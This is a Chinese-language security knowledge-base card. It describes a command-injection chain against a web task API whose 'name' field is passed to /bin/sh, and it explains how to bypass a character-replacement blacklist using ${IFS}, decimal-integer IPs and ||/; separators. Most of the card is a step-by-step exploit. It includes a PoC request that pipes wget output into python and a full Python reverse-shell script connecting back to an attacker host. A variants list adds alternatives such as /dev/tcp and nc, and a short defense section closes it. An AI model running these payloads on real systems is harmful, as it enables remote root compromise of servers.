---
id: web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe
title: 任务接口 name 字段经 /bin/sh 执行：黑名单替换 .()&:/ 与空格，用 ${IFS}、十进制 IP、分号与管道及 wget 管道加载绕过
type: scenario
domain: web
path: web/generic
technique: blacklist-replace-command-injection-ifs-decimal-ip-pipe-fetch
tags:
- command-injection
- blacklist-bypass
- ifs
- decimal-ip
- wget
- pipe
- reverse-shell
- linux
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V905
  verified_at: '2026-11-17T13:30:20+08:00'
  notes: '已对照原文与9图核对：图01响应/bin/sh: can''t open img确认name进shell；图02 dnslog测试与()&:/空格→-的替换；图04/05 cat${IFS}test3、cat${IFS}$9test3、cat<>test3；图06 POST /api_v3/teams/3/longTasks 422 Validation len failed；图07 Wget GET日志；图08 /bin/bash不存在OSError Errno2；图09 /bin/sh反弹whoami=root，工作目录/app/storage/longtask/batch-download/2021-06-10/2361，与卡一致。黑名单字符集.()&:/与空格→-、十进制IP、||/;/|与wget管道payload均与原文一致。dedup：top候选web-generic-command-injection-amp-decimal-ip-wget-reverse-shell为白名单放行&、/admin/export入口，与本文黑名单替换+longTasks入口非同一链。未验证点：|python为原文|bash后换python的合理重构(图08 python2.7 traceback佐证)，PoC未本机复跑；frontmatter无sources/source_url；原文无组件版本，未设affected_versions。'
url: /docs/web/generic/web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe/
draft: false
kb_aliases:
- longTasks name 命令注入
- 黑名单字符替换命令注入绕过
- ${IFS} 空格绕过
- 十进制 IP 绕过点号过滤
- wget 管道 python 反弹 shell
---

## 一句话结论

批量任务接口（POST /api_v3/teams/&lt;id&gt;/longTasks）的 name 字段被拼进 /bin/sh 命令执行，服务端黑名单把 `.`、`(`、`)`、`&`、`:`、`/`、空格替换为 `-`，但 `|`、`;`、`$`、`{`、`}` 等元字符未处理；用 `${IFS}` 代替空格、十进制整数 IP 代替点分 IP、`;` 与 `||` 闭合命令，再以 `wget${IFS}-q${IFS}-O${IFS}-${IFS}&lt;整数IP&gt;|python` 远程加载脚本，最终拿到 root 反弹 shell。

## 原理

- **报错指纹暴露 sink**：响应 JSON 的 message 出现 `/bin/sh: can't open img: no such file`，说明 name 值被交给 /bin/sh 解析——值 `<img>` 被 shell 当作输入重定向，sh 尝试打开文件 img 失败。同理 `whoami` 无回显，是因为命令输出未进入响应，只能通过报错或外带通道观测。
- **替换式黑名单不是防线**：服务端把 `.`、`()`、`&`、`:`、`/`、空格逐个替换成 `-`，并未拒绝请求。替换只会改变命令文本，只要找到不依赖这些字符的等价语法，注入依旧成立；被替换掉的空格是这条链最大的障碍。
- **空格替代**：`${IFS}` 展开为 shell 的内部字段分隔符（默认空格/Tab/换行），等价于空格，因此 `cat${IFS}test3` 可读文件；`${IFS}$9` 利用未定义的第 9 个位置参数展开为空串，形成更干净的分隔（原文在 CentOS 上本地验证两种写法均可行）。`<>`、`<` 重定向也可在无空格时读文件（`cat<>test3`）。
- **点号替代**：Linux 网络栈兼容 inet_aton 语义的 32 位整数地址，十进制 `3162736550` 等价于对应点分 IP，wget/ping 均可直接接受，从而绕开 `.` 被替换成 `-` 的限制。
- **分隔符残留**：`&` 虽被替换，但 `|`、`;` 不在黑名单里。`11||wget...;` 以前段无效命令（返回非零）触发 `||` 执行注入命令，末尾 `;` 闭合；后续下载链使用单 `|` 把 wget 输出管道给解释器。
- **长度上限的绕过**：把 base64/hex 编码的反弹 shell 直接内联进 name 会触发字段长度校验（响应 422，`Validation len failed`）。改为只注入一条短小的下载命令，把真正的 payload 放在攻击者 HTTP 服务上，`wget -q -O - <整数IP>|python` 流式读取并执行；URL 不写协议和端口（默认 HTTP/80），以避开 `:`、`/` 过滤。
- **无 bash 目标的自适应**：python 反弹脚本中 `subprocess.call(['/bin/bash','-i'])` 在目标上报 `OSError: [Errno 2] No such file or directory`（目标没有 /bin/bash），把解释器改成 `/bin/sh` 后成功建立交互 shell，`whoami` 回显 root。

## 触发条件

- Web 应用把用户可控字段（任务名、任务参数）拼接后经 `/bin/sh -c` 或 `sh <input>` 形式执行。
- 过滤为"字符替换为 -"的黑名单，未覆盖 `| ; $ { } < >` 等元字符；空格被替换或删除。
- 目标可出网访问攻击者 HTTP 服务（内网横向可达亦可），存在 wget；无 bash 时可用 python/perl 等。
- name 等字段存在长度上限，长 payload 会被参数校验拒绝。

## 利用步骤

1. 在响应中搜索 `bin/sh`、`error`、`sql` 等指纹，发现 `/bin/sh: can't open img: no such file`，定位 name 字段进入 shell 的拼接点。
2. `whoami` 无回显；发 dnslog payload（如 `11||ping${IFS}-c${IFS}1${IFS}xxx.dnslog.cn;`），观察报错中被替换的字符，确定黑名单为 `.`、`()`、`&`、`:`、`/`、空格 → `-`。
3. 在本地或测试环境验证空格替代：`cat${IFS}test3`、`cat${IFS}$9test3`、`cat<>test3` 均能按预期读文件。
4. 把反弹接收机 IP 转成十进制整数（如 3162736550），构造 `111||wget${IFS}3162736550;` 验证目标出网，攻击机 HTTP 日志出现 Wget 的 GET 请求。
5. 直接内联 base64/hex 反弹 shell 触发 422 `Validation len failed`，改为远程加载：攻击机 80 端口放置 python 反弹脚本。
6. 注入 `11||wget${IFS}-q${IFS}-O${IFS}-${IFS}3162736550|python;`，监听端收到连接。
7. 若脚本内 `/bin/bash` 不存在导致 OSError Errno 2，将解释器路径改为 `/bin/sh` 重新加载，成功得到 root 交互 shell（工作目录位于 /app/storage/longtask/batch-download/&lt;日期&gt;/&lt;任务号&gt;）。

## PoC

原文未给出可直接复用的完整请求，以下为文中 payload 形态（整数 IP 需按实际换算）：

```http
POST /api_v3/teams/3/longTasks HTTP/1.1
Content-Type: application/json

{"name":"11||wget${IFS}-q${IFS}-O${IFS}-${IFS}3162736550|python;","type":"fansPack","packType":"analysis","status":"active","action":"query","platforms":["weibo"],"filters":[["uid","$in",["1"]],false]}
```

攻击机 80 端口放置的 python 反弹脚本（原文最终可用版本，注意解释器为 /bin/sh）：

```python
import os,socket,subprocess
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(('192.168.99.242',1234))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
p=subprocess.call(['/bin/sh','-i'])
```

## 变体与关联

- 空格替代：`${IFS}`、`${IFS}$9`、`<`/`<>` 重定向、`%09`；点号替代：十进制/十六进制/八进制整数 IP（`0x...`、`0177...`）；分隔符：`;`、`|`、`||`、换行（取决于实际黑名单）。
- 长度受限时优先"远程加载"：wget/curl/busybox 管道到 sh/bash/python/perl；无 wget 时可用 `/dev/tcp`、nc 等。
- 关联：[[web-generic-command-injection-amp-decimal-ip-wget-reverse-shell]]（白名单放行 `&` 的另一过滤形态，同样以十进制 IP + wget 完成下载执行）、[[web-generic-command-injection-upload-filename-os-system]]（`${IFS}` 与分号注入的另一入口）。

## 检测与防御

- 不要经 shell 拼接：改用 argv 数组执行（`subprocess.run([...], shell=False)`）或固定命令模板，禁止 `sh -c`。
- 字符替换式黑名单不是防线：应使用严格白名单（仅字母数字并显式拒绝所有 shell 元字符），先解码再校验，校验后不得再拼接。
- 任务执行进程降权，禁止服务器主动出网与内网横向；审计 wget/curl/bash/python 的异常外联与子进程。
- 监控任务名等字段中的 `${IFS}`、`;`、`|`、数字形式 IP 和超长值；错误响应中不要回显 /bin/sh 原始报错。
